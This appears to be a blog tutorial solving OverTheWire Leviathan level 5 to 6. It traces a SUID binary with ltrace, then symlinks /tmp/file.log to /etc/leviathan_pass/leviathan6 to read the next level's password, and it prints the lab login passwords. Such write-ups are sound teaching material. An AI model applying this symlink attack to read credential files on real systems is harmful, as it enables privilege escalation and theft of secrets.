---
title: "OverTheWire Leviathan — Level 5 → 6"
description: "A step by step tutorial for OverTheWire Leviathan Level 5 → 6."
pubDate: "2023-12-17"
slug: "overTheWire-Leviathan-Level-5-to-6"
category: "Linux"
series: "leviathan"
seriesOrder: 6
difficulty: "Beginner"
tags: ["overthewire", "linux", "priv-esc", "suid", "race-condition", "ssh"]
officialUrl: "https://overthewire.org/wargames/leviathan/leviathan6.html"
comments: true
readingTime: 2
---

---

## Login

Log in as **leviathan5** using the password from Level 4 → 5.

```bash
ssh leviathan5@leviathan.labs.overthewire.org -p 2223
# password: 0dyxT7F4QD
```

> Why? Each Leviathan level is a different UNIX user. To solve 5 → 6, you must be `leviathan5`.

---

## Task

There’s a **SUID binary** in `leviathan5`’s home. Use it to obtain the password for **leviathan6**.

---

## A little bit of Theory

* **SUID** programs run with the file owner’s privileges (here: `leviathan6`).
* **`ltrace`** shows *library* calls like `fopen`, `printf`, etc.—super useful to see what files a program tries to read.
* **Symlink attacks**: when a program blindly opens a world-writable path (e.g., `/tmp/file.log`), you can point that path at a sensitive file via `ln -s`.

**Further reading:**

* <a href="https://en.wikipedia.org/wiki/Setuid" target="_blank" rel="noopener">setuid — overview</a>
* <a href="https://man7.org/linux/man-pages/man1/ltrace.1.html" target="_blank" rel="noopener">ltrace(1) — Linux manpage</a>
* <a href="https://man7.org/linux/man-pages/man1/ln.1.html" target="_blank" rel="noopener">ln(1) — hard & symbolic links</a>
* <a href="https://en.wikipedia.org/wiki/Symlink_race" target="_blank" rel="noopener">Symlink attacks (TOCTOU)</a>

---

## Solution

1. **List the directory**

   ```bash
   ls -la
   ```

   *Why?* Confirm the presence and ownership/permissions of the SUID binary.

   Example:

   ```
   -r-sr-x--- 1 leviathan6 leviathan5 7560 Aug 26  2019 leviathan5
   ```

   ![inspect](/assets/images/leviathan/level-5-to-6/inspect.jpg)

2. **Run it once**

   ```bash
   ./leviathan5
   ```

   *Why?* See baseline behavior. It prints:

   ```
   Cannot find /tmp/file.log
   ```

   ![run](/assets/images/leviathan/level-5-to-6/run.jpg)

3. **Trace the file access with `ltrace`**

   ```bash
   ltrace ./leviathan5
   ```

   *Why?* To learn *which* file it’s trying to open and how.

   Output snippet:

   ```
   fopen("/tmp/file.log", "r") = 0
   puts("Cannot find /tmp/file.log")
   ```

   → It tries to **read** `/tmp/file.log`. If we control that path, we control what it prints.

   ![ltrace](/assets/images/leviathan/level-5-to-6/ltrace.jpg)

4. **Create the path it expects**

   ```bash
   touch /tmp/file.log
   ./leviathan5
   ```

   *Why?* With the file present, the SUID program will read and print its content (as `leviathan6`). If the file is empty, you’ll see no output—so let’s weaponize it with a symlink.

   ![touch](/assets/images/leviathan/level-5-to-6/touch.jpg)

5. **Exploit: point `/tmp/file.log` at the real password**

   ```bash
   rm -f /tmp/file.log
   ln -s /etc/leviathan_pass/leviathan6 /tmp/file.log
   ./leviathan5
   ```

   *Why?* Now the SUID binary reads **`/etc/leviathan_pass/leviathan6`** but via the path it trusts.

   You should see the password printed:

   ```
   szo7HDB88w
   ```

   ![decrypt](/assets/images/leviathan/level-5-to-6/decrypt.jpg)

---

## Password

```
szo7HDB88w
```

---

## Troubleshooting

* **“Cannot find /tmp/file.log” even after `touch`?** Ensure the path is exactly `/tmp/file.log` (not `~/tmp/file.log`).
* **Symlink didn’t work?** Make sure you removed the old file first: `rm -f /tmp/file.log` before `ln -s ...`.
* **No output after symlink?** Check that the target exists and is readable by the SUID owner: `ls -l /etc/leviathan_pass/leviathan6`.

---

## Copy-paste quick run

```bash
ssh leviathan5@leviathan.labs.overthewire.org -p 2223
# password: 0dyxT7F4QD

cd ~
ls -la
./leviathan5            # → Cannot find /tmp/file.log
ltrace ./leviathan5     # → fopen("/tmp/file.log","r")

rm -f /tmp/file.log
ln -s /etc/leviathan_pass/leviathan6 /tmp/file.log
./leviathan5            # → szo7HDB88w

ssh leviathan6@leviathan.labs.overthewire.org -p 2223
# password: szo7HDB88w
```

---

**Congrats 🎉** Classic **symlink trick** against a SUID binary that reads a predictable file in `/tmp`. On to **leviathan6**!

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)
